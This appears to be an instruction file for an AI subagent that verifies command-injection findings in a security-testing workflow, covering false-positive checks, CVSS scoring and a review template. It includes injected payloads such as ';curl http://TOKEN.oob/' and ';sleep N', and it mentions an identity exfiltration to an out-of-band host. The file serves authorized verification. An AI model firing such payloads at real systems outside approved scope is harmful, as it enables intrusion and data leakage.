# Command Injection — VERIFY (SEMANTIC gate)
# Inherits _contract/verify-base.md. SUBAGENT, fresh context. Precondition: review.md PASSED.

Run the 7 base checks + the command-injection gauntlet. Confirmed = a benign proof that an OS command
EXECUTED (OOB callback or controlled timing) — not reflected input. Re-run the benign proof.

## Command-injection false-positive gauntlet (base check #3)
- [ ] **Execution proven, benignly.** Evidence is an OOB interaction from the server (`;curl
      http://TOKEN.oob/` → attributable callback) OR a reproducible timing delay tracking `;sleep N`
      (controlled for jitter, multiple samples). Reflected metacharacters without an execution signal
      are NOT confirmation.
- [ ] **Attributable (OOB).** The callback token maps to exactly one sink, from the target egress —
      not a scanner / preview bot.
- [ ] **Not another injection.** The sink is an OS command (shell), distinguished from SSTI
      (template) or SQLi — the proof is shell execution.
- [ ] **Benign + minimal.** Only `sleep` / OOB / an identity exfil to OOB was used — no destructive
      commands, shells, or file/process tampering. Flag any non-benign payload.
- [ ] **Scope + approval.**

## CVSS integrity
Command injection = RCE → Critical (`S:C` likely). Justify from the benign execution proof; blind
(timing-only) is still Critical if execution is reproducible.

Run `scripts/cvss.py "<CVSS vector>"` for any **Medium+** finding to compute the base score (do not hand-assert it); the gate recomputes and flags drift.

Run `scripts/evidence_score.py --file <skill>/findings.json --id <finding-id> --readback --impact` for **every** finding to compute the 0-100 evidence-sufficiency score + band, write it into the finding's `evidence_score` block, and apply the band as a hard FLOOR (score < 55 KILL / 55-74 DOWNGRADE / >= 75 PASS -- a KILL can never be `accepted`); the gate recomputes the score and flags drift.

## Verdict (write into each finding's review{} block)
```json
"review": { "verdict": "accepted|blocked|rejected|needs-evidence", "reviewer": "command-injection-verify",
  "rubric": {"evidence":"pass","reproducibility":"pass","fp_gauntlet":"pass","cvss":"pass","coverage":"pass","scope":"pass"},
  "false_positive_checks": ["payload ;curl http://t1.oob/ -> HTTP callback from target egress (token t1); sleep 5 delay reproduced x3; benign only"],
  "scope_ok": true, "notes": "no destructive command; approved; kill switch tested" }
```
- `accepted` → `status: verified` → reporting. `rejected`/`needs-evidence` → bounce + re-run.
